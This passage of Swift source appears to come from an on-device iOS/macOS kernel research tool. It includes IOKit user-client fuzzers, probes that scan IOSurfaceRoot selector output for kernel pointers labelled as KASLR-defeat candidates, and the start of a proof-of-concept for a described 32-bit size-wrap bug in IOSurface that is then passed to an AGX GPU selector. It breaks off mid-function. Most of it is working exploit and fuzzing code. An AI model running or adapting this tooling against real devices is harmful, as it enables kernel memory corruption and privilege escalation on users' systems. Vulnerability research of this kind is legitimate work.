        let journal = docDir + "/cfuzz_journal.log"
        if !FileManager.default.fileExists(atPath: journal) {
            FileManager.default.createFile(atPath: journal, contents: nil)
        }
        let jh = FileHandle(forWritingAtPath: journal)
        jh?.seekToEndOfFile()
        func note(_ s: String) { jh?.write(Data("\(Date()): \(s)\n".utf8)) }

        guard let dict = ioMatch(service) else { return "cfuzz: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict)
        if svc == 0 { return "cfuzz: \(service) not present\n" }
        var conn: UInt32 = 0
        if ioOpen(svc, task, openType, &conn) != 0 || conn == 0 {
            return String(format: "cfuzz: open %@ type %u failed\n", service, openType)
        }
        defer { _ = ioClose(conn) }

        // xorshift64* — deterministic so a drift case can be replayed via seed.
        var state = seed == 0 ? 0x9e37_79b9_7f4a_7c15 : seed
        func rnd() -> UInt64 {
            state ^= state >> 12; state ^= state << 25; state ^= state >> 27
            return state &* 2685821657736338717
        }

        var input = [UInt64](repeating: 0, count: max(sic, 1))
        var sIn = [UInt8](repeating: 0, count: max(st, 1))
        var out = [UInt64](repeating: 0, count: max(soc, 1))
        var sOut = [UInt8](repeating: 0, count: max(sos, 1))
        var soCnt: UInt32 = UInt32(soc)
        var sosCnt = sos

        func callOnce() -> UInt32 {
            if useAsync, let af = asyncCall {
                var wake: UInt32 = 0
                _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
                var refs: [UInt64] = [1, 2, 3, 4, 5, 6, 7, 8]
                let kr: Int32 = refs.withUnsafeMutableBufferPointer { rp -> Int32 in
                    sIn.withUnsafeBytes { src -> Int32 in
                        sOut.withUnsafeMutableBytes { dst -> Int32 in
                            af(conn, sel, wake, rp.baseAddress, 8, input, UInt32(sic),
                               src.baseAddress!, st, &out, &soCnt, dst.baseAddress!, &sosCnt)
                        }
                    }
                }
                _ = mach_port_deallocate(mach_task_self_, wake)
                return UInt32(bitPattern: kr)
            }
            let kr: Int32 = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    sync(conn, sel, input, UInt32(sic), src.baseAddress!, st,
                         &out, &soCnt, dst.baseAddress!, &sosCnt)
                }
            }
            return UInt32(bitPattern: kr)
        }

        func fillRandom() {
            for i in 0..<input.count { input[i] = rnd() }
            for i in 0..<sIn.count { sIn[i] = UInt8(truncatingIfNeeded: rnd() >> 7) }
            for (off, val, wdt) in fixed {
                var v = val
                for b in 0..<max(wdt, 1) {
                    let o = off + b
                    if o >= 0 && o < sIn.count { sIn[o] = UInt8(v & 0xff) }
                    v >>= 8
                }
            }
        }

        for i in 0..<input.count { input[i] = 0 }
        for i in 0..<sIn.count { sIn[i] = 0 }
        let base = callOnce()

        var drift = 0
        var lines = [String(format: "cfuzz: %@ sel %u %@ si=%d st=%#x so=%d sto=%#x iters=%d seed=%#llx",
                            service, sel, useAsync ? "async" : "sync", sic, st, soc, sos, iters, seed),
                     String(format: "  baseline(zeroed) -> 0x%08x  journal %@", base, journal)]
        for it in 0..<iters {
            fillRandom()
            note("PRE svc=\(service) sel=\(sel) it=\(it)")
            let code = callOnce()
            if code != base {
                drift += 1
                note(String(format: "DRIFT it=%d code=0x%08x", it, code))
                if drift <= 8 { lines.append(String(format: "  drift it %d -> 0x%08x", it, code)) }
            }
        }
        note(String(format: "DONE iters=%d drift=%d base=0x%08x", iters, drift, base))
        lines.append(String(format: "  drift %d/%d vs 0x%08x%@", drift, iters, base,
                            drift == 0 ? " — content-independent" : " — CONTENT SENSITIVE"))
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdSelSweep(args: [String]) -> String {
        var only: String? = nil
        var svcList: [String]? = nil
        var skip = Set<String>()
        var onlySel: Int? = nil
        var npat = 4
        var budget = 30.0
        for a in args {
            if a.hasPrefix("svc=") {
                let v = String(a.dropFirst(4))
                if v.contains(",") { svcList = v.split(separator: ",").map(String.init) }
                else { only = v }
            }
            else if a.hasPrefix("skip=") { skip = Set(String(a.dropFirst(5)).split(separator: ",").map(String.init)) }
            else if a.hasPrefix("sel=") { onlySel = Int(a.dropFirst(4)) }
            else if a.hasPrefix("pats=") { npat = max(1, min(4, Int(a.dropFirst(5)) ?? 4)) }
            else if a.hasPrefix("secs=") { budget = Double(a.dropFirst(5)) ?? 30 }
        }
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else { return "selsweep: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "selsweep: dlsym missing\n"
        }
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        let journal = docDir + "/selsweep_journal.log"
        let digestPath = docDir + "/selsweep.txt"
        if !FileManager.default.fileExists(atPath: journal) {
            FileManager.default.createFile(atPath: journal, contents: nil)
        }
        let jh = FileHandle(forWritingAtPath: journal)
        jh?.seekToEndOfFile()
        func note(_ line: String) {
            jh?.write(Data("\(Date()): \(line)\n".utf8))
        }

        // Structure-size ladder for kIOUCVariableStructureSize. Small sizes
        // first, then the sizes where off-by-one/rounding bugs live, then a
        // couple of large ones. Kept short because a shape with both st and sos
        // variable multiplies out.
        let ladder = [0, 1, 4, 8, 16, 24, 0x58, 0x100, 0x1ff, 0x400]
        let KERNEL_PTR: UInt64 = 0xfffffff007004000

        func shapesFor(_ name: String) -> [SvcSweepTable.Shape] {
            if let e = SvcSweepTable.services.first(where: { $0.name == name }) {
                return e.shapes
            }
            if SvcSweepTable.genericServices.contains(name) {
                return SvcSweepTable.genericShapes
            }
            return []
        }

        // Deterministic service order: exact-shape services first (the point of
        // this campaign), then the generic-surface set.
        var svcNames = SvcSweepTable.services.map { $0.name }
        svcNames += SvcSweepTable.genericServices
        if let l = svcList { svcNames = l }
        else if let o = only { svcNames = [o] }
        if !skip.isEmpty { svcNames = svcNames.filter { !skip.contains($0) } }

        let deadline = Date().addingTimeInterval(budget)
        var lines = ["selsweep: \(svcNames.count) service(s), \(npat) pattern(s), "
                     + "budget \(Int(budget))s", "journal: \(journal)"]
        var totalCalls = 0

        for name in svcNames {
            guard let dict = ioMatch(name) else { lines.append("  \(name): no dict"); continue }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { lines.append("  \(name): not present"); continue }
            var conn: UInt32 = 0
            var usedType: UInt32 = 0
            var opened = false
            for t: UInt32 in 0...3 {
                conn = 0
                if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { usedType = t; opened = true; break }
            }
            if !opened { lines.append("  \(name): cannot open (t0..t3)"); continue }
            var cname = [CChar](repeating: 0, count: 128)
            let ckr = cname.withUnsafeMutableBufferPointer { ioGetClass(conn, $0.baseAddress) }
            let connClass = ckr == 0 ? String(cString: cname) : "?\(ckr)"

            let shapes = shapesFor(name)
            // hits keyed by (skey) where skey = si,st,so,sos; value = codes by pattern
            var reached: [String: [UInt32?]] = [:]
            var selOrder: [Int] = []
            var seenSel = Set<Int>()
            var calls = 0
            var guardHits = 0

            for sh in shapes {
                if let s = onlySel, sh.sel != s { continue }
                if Date() > deadline { break }
                if !seenSel.contains(sh.sel) { seenSel.insert(sh.sel); selOrder.append(sh.sel) }
                let stSizes = sh.st < 0 ? ladder : [sh.st]
                let sosSizes = sh.sos < 0 ? ladder : [sh.sos]
                // cap the cross product: if both are variable, pair the ladders
                var pairs: [(Int, Int)] = []
                if sh.st < 0 && sh.sos < 0 {
                    for i in ladder.indices { pairs.append((ladder[i], ladder[i])) }
                    pairs.append((0, ladder[ladder.count - 1]))
                    pairs.append((ladder[ladder.count - 1], 0))
                } else {
                    for a in stSizes { for b in sosSizes { pairs.append((a, b)) } }
                }
                for (stSize, sosSize) in pairs {
                    for pat in 0..<npat {
                        if Date() > deadline { break }
                        note("PRE svc=\(name) sel=\(sh.sel) si=\(sh.si) st=\(stSize) "
                             + "so=\(sh.so) sos=\(sosSize) pat=\(pat)")
                        var input = [UInt64](repeating: 0, count: max(sh.si, 1))
                        for i in 0..<sh.si {
                            switch pat {
                            case 1: input[i] = UInt64(i + 1)
                            case 2: input[i] = 0xffffffffffffffff
                            case 3: input[i] = KERNEL_PTR
                            default: input[i] = 0
                            }
                        }
                        var sIn = [UInt8](repeating: 0, count: max(stSize, 1))
                        let gcount = 64
                        var sOut = [UInt8](repeating: 0xAA, count: max(sosSize, 1) + gcount)
                        for i in 0..<max(stSize, 1) {
                            switch pat {
                            case 1: sIn[i] = UInt8(truncatingIfNeeded: i)
                            case 2: sIn[i] = 0xff
                            default: sIn[i] = 0
                            }
                        }
                        if pat == 3 {   // repeating little-endian kernel-text pointer
                            var i = 0
                            while i + 8 <= stSize {
                                for j in 0..<8 {
                                    sIn[i + j] = UInt8(truncatingIfNeeded: KERNEL_PTR >> UInt64(8 * j))
                                }
                                i += 8
                            }
                        }
                        var out = [UInt64](repeating: 0, count: max(sh.so, 1))
                        var soCnt: UInt32 = UInt32(sh.so)
                        var stoCnt = sosSize
                        let kr = sIn.withUnsafeBytes { src -> Int32 in
                            sOut.withUnsafeMutableBytes { dst -> Int32 in
                                call(conn, UInt32(sh.sel), input, UInt32(sh.si),
                                     src.baseAddress!, stSize, &out, &soCnt,
                                     dst.baseAddress!, &stoCnt)
                            }
                        }
                        calls += 1; totalCalls += 1
                        // guard: any byte past the declared output size changed?
                        if sosSize >= 0 {
                            var over = false
                            sOut.withUnsafeMutableBytes { dst -> Void in
                                let p = dst.baseAddress!.assumingMemoryBound(to: UInt8.self)
                                for i in sosSize..<(sosSize + gcount) where p[i] != 0xAA { over = true; break }
                            }
                            if over { guardHits += 1 }
                        }
                        let code = UInt32(bitPattern: kr)
                        if code != 0xe00002c2 {
                            let skey = "\(sh.sel)/\(sh.si)/\(sh.st)/\(sh.so)/\(sh.sos)/\(stSize)/\(sosSize)"
                            if reached[skey] == nil { reached[skey] = [UInt32?](repeating: nil, count: npat) }
                            reached[skey]![pat] = code
                        }
                    }
                }
            }
            _ = ioClose(conn)
            let nReached = reached.count
            lines.append("  \(name): type \(usedType) client=\(connClass), "
                         + "\(shapes.count) shapes, \(calls) calls, \(nReached) reached"
                         + (guardHits > 0 ? ", GUARD=\(guardHits)" : ""))
            for sel in selOrder {
                var sbuf: [String] = []
                for sh in shapes where sh.sel == sel {
                    let stSizes = sh.st < 0 ? ladder : [sh.st]
                    let sosSizes = sh.sos < 0 ? ladder : [sh.sos]
                    var pairs: [(Int, Int)] = []
                    if sh.st < 0 && sh.sos < 0 {
                        for i in ladder.indices { pairs.append((ladder[i], ladder[i])) }
                        pairs.append((0, ladder[ladder.count - 1]))
                        pairs.append((ladder[ladder.count - 1], 0))
                    } else { for a in stSizes { for b in sosSizes { pairs.append((a, b)) } } }
                    for (stSize, sosSize) in pairs {
                        let skey = "\(sh.sel)/\(sh.si)/\(sh.st)/\(sh.so)/\(sh.sos)/\(stSize)/\(sosSize)"
                        guard let codes = reached[skey] else { continue }
                        var distinct = Set<UInt32>()
                        var n = 0
                        for c in codes { if let c = c { distinct.insert(c); n += 1 } }
                        let star = distinct.count > 1 ? "*" : " "
                        let cd = distinct.sorted().map { String(format: "0x%08x", $0) }
                            .joined(separator: ",")
                        let stTag = sh.st < 0 ? "st=VAR[\(stSize)]" : "st=\(sh.st)"
                        let sosTag = sh.sos < 0 ? "sos=VAR[\(sosSize)]" : "sos=\(sh.sos)"
                        sbuf.append(String(format: "     %@ si=%-2d %@ so=%-2d %@ -> %@ (%dp)",
                                           star, sh.si, stTag, sh.so, sosTag, cd, n))
                    }
                }
                if !sbuf.isEmpty {
                    lines.append(String(format: "     sel %-3d", sel))
                    lines.append(contentsOf: sbuf)
                }
            }
        }
        lines.append("  total calls: \(totalCalls)")
        let digest = lines.joined(separator: "\n") + "\n"
        try? digest.write(toFile: digestPath, atomically: true, encoding: .utf8)
        note("DONE calls=\(totalCalls)")
        return digest + "digest: \(digestPath)\n"
    }

    /// AppleCLCD2 opens IOMobileFramebufferUserClient — same dispatch as IMF [O STATUS §126].
    private func cmdCLCDFuzz(args: [String]) -> String {
        _ = args
        return cmdIMFFuzz(args: ["AppleCLCD2"])
    }

    /// IOSurfaceAcceleratorClient legacy IOExternalMethod 0x30 table @ 0x7e42e70 [O STATUS §125].
    private func cmdScalerFuzz(args: [String]) -> String {
        _ = args
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0, 0, 0), (1, 0, 0x1b0, 0, 0), (2, 0, 0, 0, 0), (3, 0, 0, 0, 0),
            (4, 0, 0x20, 0, 0), (5, 0, 0, 1, 0), (6, 0, 0xfa8, 0, 0),
            (7, 0, 8, 0, 0), (8, 0, 8, 0, 0), (9, 0, 0x10, 0, 0),
            (10, 0, 0x18, 0, 0), (11, 0, 0, 0, 0x298),
        ]
        return ioExactMethodProbe(service: "AppleM2ScalerCSCDriver", label: "scalerfuzz",
                                  probes: probes)
    }

    /// Pinned probes across the largest post-census surfaces (no panic-hunt races).
    private func cmdSurfHunt(args: [String]) -> String {
        _ = args
        var out = ["surfhunt: pinned non-destructive IOKit battery [O shapes from 24A446 KC]"]
        out.append("")
        out.append("--- AppleCLCD2 (IMF client) ---")
        out.append(cmdCLCDFuzz(args: []))
        out.append("--- AppleM2ScalerCSCDriver ---")
        out.append(cmdScalerFuzz(args: []))
        out.append("--- H1xANELoadBalancer type 1 ---")
        out.append(cmdANEFuzz(args: []))
        out.append("--- IOSurfaceRoot sel 19 + 17 (table A) ---")
        out.append(cmdIOSCall(args: ["19", "pin", "st=24"]))
        out.append(cmdIOSCall(args: ["17", "pin", "async"]))
        return out.joined(separator: "\n") + "\n"
    }

    // MARK: - iosleak6: IOSurfaceRoot sel 6 (create_surface_fast_path) output scan [O KC 24A446]
    // sel 6 fn @ 0xfffffff009c5f424 → handler @ 0xfffffff009c62478 (SurfaceRootUserClient.cpp)
    // Input: st=32 — 8-byte parent handle + 6×u32 (BytesPerRow,BytesPerElement,Width,Height,PixelFormat,AllocSize)
    // Output: sto=3176 — full surface descriptor; scan for kernel-range pointers (KASLR defeat candidate)
    private func cmdIOSLeak6(args: [String]) -> String {
        let width: UInt32 = args.count > 0 ? (UInt32(args[0]) ?? 128) : 128
        let height: UInt32 = args.count > 1 ? (UInt32(args[1]) ?? 128) : 128
        let pixFmt: UInt32 = 0x42475241  // 'BGRA'
        let bpe: UInt32 = 4
        let bpr: UInt32 = width * bpe
        let allocSz: UInt32 = bpr * height

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "iosleak6: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "iosleak6: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOSurfaceRoot") else { return "iosleak6: matching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "iosleak6: IOSurfaceRoot not found\n" }
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else { return "iosleak6: open failed\n" }
        defer { _ = ioClose(conn) }

        // Build 32-byte input struct: 8-byte parent (0) + 6×u32
        // Field order [O 24A446 handler disasm 0x...62560-62620 + string dump @0xfffffff0078a2000]:
        //   +8 Width, +12 Height, +16 PixelFormat, +20 BytesPerElement, +24 BytesPerRow, +28 AllocSize
        var inBuf = [UInt8](repeating: 0, count: 32)
        // parent handle at bytes 0-7: 0 (no parent)
        func writeU32(_ v: UInt32, at off: Int) {
            inBuf[off+0] = UInt8(v & 0xff); inBuf[off+1] = UInt8((v >> 8) & 0xff)
            inBuf[off+2] = UInt8((v >> 16) & 0xff); inBuf[off+3] = UInt8((v >> 24) & 0xff)
        }
        writeU32(width,     at: 8)   // IOSurfaceWidth
        writeU32(height,    at: 12)  // IOSurfaceHeight
        writeU32(pixFmt,    at: 16)  // IOSurfacePixelFormat
        writeU32(bpe,       at: 20)  // IOSurfaceBytesPerElement
        writeU32(bpr,       at: 24)  // IOSurfaceBytesPerRow
        writeU32(allocSz,   at: 28)  // IOSurfaceAllocSize

        var outBuf = [UInt8](repeating: 0xab, count: 3176)  // pre-fill with sentinel
        var outSz = 3176
        var outScalars = [UInt64](repeating: 0, count: 1)
        var outScalarCnt: UInt32 = 0
        let kr = inBuf.withUnsafeBytes { src in
            outBuf.withUnsafeMutableBytes { dst -> Int32 in
                callFn(conn, 6, nil, 0, src.baseAddress!, 32,
                       &outScalars, &outScalarCnt, dst.baseAddress!, &outSz)
            }
        }

        var lines = ["iosleak6 — IOSurfaceRoot sel 6 (create_surface_fast_path) [O KC 24A446]",
                     "  input: width=\(width) height=\(height) pixFmt=0x\(String(pixFmt, radix: 16)) bpr=\(bpr) allocSz=\(allocSz)",
                     String(format: "  kr=0x%08x  outSz=%d", UInt32(bitPattern: kr), outSz)]

        if kr != 0 {
            lines.append("  → selector returned error; no output data")
            lines.append("  note: kr=0xe00002bd=kIOReturnNoMemory if parent handle or dims invalid")
            lines.append("        try: iosleak6 128 128 (default) or iosleak6 64 64")
            return lines.joined(separator: "\n") + "\n"
        }

        // Scan output for 64-bit kernel-range values
        let kernLo: UInt64 = 0xfffffff000000000
        let kernHi: UInt64 = 0xffffffff_ffffffff
        var ptrs: [(offset: Int, value: UInt64)] = []
        var nonZero = 0
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v != 0 { nonZero += 1 }
            if v >= kernLo && v <= kernHi { ptrs.append((i, v)) }
        }
        lines.append("  output: \(outSz) bytes, non-zero u64s=\(nonZero), kernel-range ptrs=\(ptrs.count)")
        if !ptrs.isEmpty {
            lines.append("  ** KERNEL POINTER LEAK [O] — KASLR defeat candidate **")
            for (off, v) in ptrs.prefix(16) {
                lines.append(String(format: "    [+0x%03x] 0x%016x", off, v))
            }
        } else {
            lines.append("  no kernel-range pointers in output — output may be zeroed by IOKit")
        }
        // Dump every non-zero u64 with offset (candidate surface-ID hunt for sel 34)
        lines.append("  all non-zero u64s:")
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v != 0 {
                lines.append(String(format: "    [+0x%03x] 0x%016x", i, v))
            }
        }
        // Print first 128 bytes as hex for manual inspection
        lines.append("  first 128 bytes of output:")
        let dumpLen = min(128, outSz)
        for row in stride(from: 0, to: dumpLen, by: 16) {
            let end = min(row + 16, dumpLen)
            let hex = outBuf[row..<end].map { String(format: "%02x", $0) }.joined(separator: " ")
            lines.append(String(format: "    %03x: %@", row, hex))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ios34: IOSurfaceRoot sel 34 — scalar in → 3176-byte descriptor out
    // fn @ 0xfffffff009c60130 [O]. 0xe00002bf with scalar=0 → content-gated. Probe scalar.
    private func cmdIOS34(args: [String]) -> String {
        let arg = args.first ?? "auto"
        var scalar: UInt64 = 0
        if arg != "auto" {
            var s = arg
            var base = 10
            if s.hasPrefix("0x") || s.hasPrefix("0X") { s = String(s.dropFirst(2)); base = 16 }
            scalar = UInt64(s, radix: base) ?? 0
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "ios34: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "ios34: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        // Official-API create: IOSurfaceCreate + IOSurfaceGetID (public, no entitlements).
        // [O] IOSurfaceID is uint32 — matches sel34 thunk taking low32 of scalar.
        guard let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
              let fCreate = dlsym(surfKit, "IOSurfaceCreate"),
              let fGetID = dlsym(surfKit, "IOSurfaceGetID") else {
            return "ios34: dlopen IOSurface / dlsym create/getid failed\n"
        }
        typealias CFCreateFn = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
        typealias GetIDFn = @convention(c) (CFTypeRef) -> UInt32
        let createFn = unsafeBitCast(fCreate, to: CFCreateFn.self)
        let getIDFn = unsafeBitCast(fGetID, to: GetIDFn.self)
        let props: CFDictionary = [
            "IOSurfaceWidth": 64,
            "IOSurfaceHeight": 64,
            "IOSurfacePixelFormat": 0x42475241,
            "IOSurfaceBytesPerElement": 4,
            "IOSurfaceBytesPerRow": 256,
            "IOSurfaceAllocSize": 16384,
        ] as CFDictionary
        guard let cfRef = createFn(props as CFDictionary)?.takeRetainedValue() else {
            return "ios34: IOSurfaceCreate returned nil\n"
        }
        let officialID = getIDFn(cfRef)
        if arg == "auto" { scalar = UInt64(officialID) }

        guard let dict = ioMatch("IOSurfaceRoot") else { return "ios34: matching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "ios34: IOSurfaceRoot not found\n" }
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else { return "ios34: open failed\n" }
        defer { _ = ioClose(conn) }

        func ioTag(_ kr: Int32) -> String { String(format: "0x%08x", UInt32(bitPattern: kr)) }

        // Prime UC state: sel 6 create_surface_fast_path first on THIS connection.
        // [I] sel34 handler needs UC+0xF8 (parent/attached surface) non-null; fresh UC → unconditional
        // 0xe00002bf from 0xfffffff009c7017c before any ID lookup. Create to populate UC state.
        var primeBuf = [UInt8](repeating: 0, count: 32)
        func pw(_ v: UInt32, at off: Int) {
            primeBuf[off+0] = UInt8(v & 0xff); primeBuf[off+1] = UInt8((v >> 8) & 0xff)
            primeBuf[off+2] = UInt8((v >> 16) & 0xff); primeBuf[off+3] = UInt8((v >> 24) & 0xff)
        }
        let pw64: UInt32 = 64
        pw(pw64, at: 8); pw(pw64, at: 12); pw(0x42475241, at: 16)  // W,H,'BGRA'
        pw(4, at: 20)                                              // BPE
        pw(64 * 4, at: 24)                                         // BPR
        pw(64 * 4 * 64, at: 28)                                    // AllocSize
        var primeOut = [UInt8](repeating: 0, count: 3176)
        var primeOutSz = 3176
        var primeKr: Int32 = 0
        primeBuf.withUnsafeBytes { src in
            primeOut.withUnsafeMutableBytes { dst in
                primeKr = callFn(conn, 6, nil, 0, src.baseAddress!, 32,
                                 nil, nil, dst.baseAddress!, &primeOutSz)
            }
        }

        var outBuf = [UInt8](repeating: 0xab, count: 3176)
        var outSz = 3176
        var outScalars = [UInt64](repeating: 0, count: 2)
        var outScalarCnt: UInt32 = 0
        let kr: Int32 = withUnsafePointer(to: scalar) { sp in
            outBuf.withUnsafeMutableBytes { dst -> Int32 in
                callFn(conn, 34, sp.advanced(by: 0), 1, nil, 0,
                       &outScalars, &outScalarCnt, dst.baseAddress!, &outSz)
            }
        }

        var lines = ["ios34 — IOSurfaceRoot sel 34 [O fn 0xfffffff009c60130]",
                     "  official surface ID (IOSurfaceGetID)=\(officialID)",
                     String(format: "  prime(sel6 create)=%@", ioTag(primeKr)),
                     String(format: "  scalar=0x%016x  kr=%@  outSz=%d scalarOut=%d(as u32: 0x%08x)",
                            scalar, ioTag(kr), outSz, outScalarCnt, outScalars.first.map { UInt32(truncatingIfNeeded: $0) } ?? 0)]
        if kr != 0 {
            return lines.joined(separator: "\n") + "\n"
        }
        let kernLo: UInt64 = 0xfffffff000000000
        var kernHits = 0
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v >= kernLo { kernHits += 1 }
        }
        lines.append("  kernel-range ptrs=\(kernHits); non-zero u64s:")
        var nz = 0
        for i in stride(from: 0, to: min(outSz, 3176) - 7, by: 8) {
            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v != 0 { nz += 1; lines.append(String(format: "    [+0x%03x] 0x%016x", i, v)) }
        }
        if nz == 0 { lines.append("    (all zero)") }
        lines.append("  first 64 bytes:")
        let dumpLen = min(64, outSz)
        for row in stride(from: 0, to: dumpLen, by: 16) {
            let end = min(row + 16, dumpLen)
            let hex = outBuf[row..<end].map { String(format: "%02x", $0) }.joined(separator: " ")
            lines.append(String(format: "    %03x: %@", row, hex))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// F1OOB on-device repro — the IOSurface compressed-plane 32-bit wrap.
    ///
    /// The kernel computes `(DataRegionBytesPerSlice + HeaderRegionBytesPerSlice)
    /// * SliceCount` in 32 bits. With data=0x4000, header=0x40000000, slices=4 the
    /// product is 0x100010000 and truncates to 0x10000, so a 4 GiB + 64 KiB
    /// logical region passes a 0x10000 allocation check. 24A446 has this exact
    /// sequence at 0xfffffff009c42e68 (and 27.2/27.3 carry it unchanged).
    ///
    /// Stage 1 (default): create through both the public IOSurfaceCreate path and
    /// the raw IOSurfaceRoot sel0 XML path the PoC uses (normal, wrap, and a
    /// no-wrap control), on ONE connection kept open. Stage 2 (`f1test agx`):
    /// hand the still-live wrap surface and a plain control to AGXAcceleratorG14P
    /// sel8 with resource type 0x82 and report the GPU VA/span. Keeping the
    /// connection open is required: closing it releases the surface, and AGX then
    /// reports "invalid IOSurface ID".
    private func cmdF1Test(args: [String]) -> String {
        let wantAGX = args.contains("agx")

        func xml(headerPerSlice: UInt32, alloc: UInt32 = 0x10000,
                 dataPerSlice: UInt32 = 0x4000, slices: UInt32 = 4) -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>64</integer>"
                + "<key>IOSurfaceHeight</key><integer>64</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "<key>IOSurfaceAllocSize</key><integer>\(alloc)</integer>"
                + "<key>IOSurfaceSliceCount</key><integer>\(slices)</integer>"
                + "<key>IOSurfacePlaneInfo</key><array><dict>"
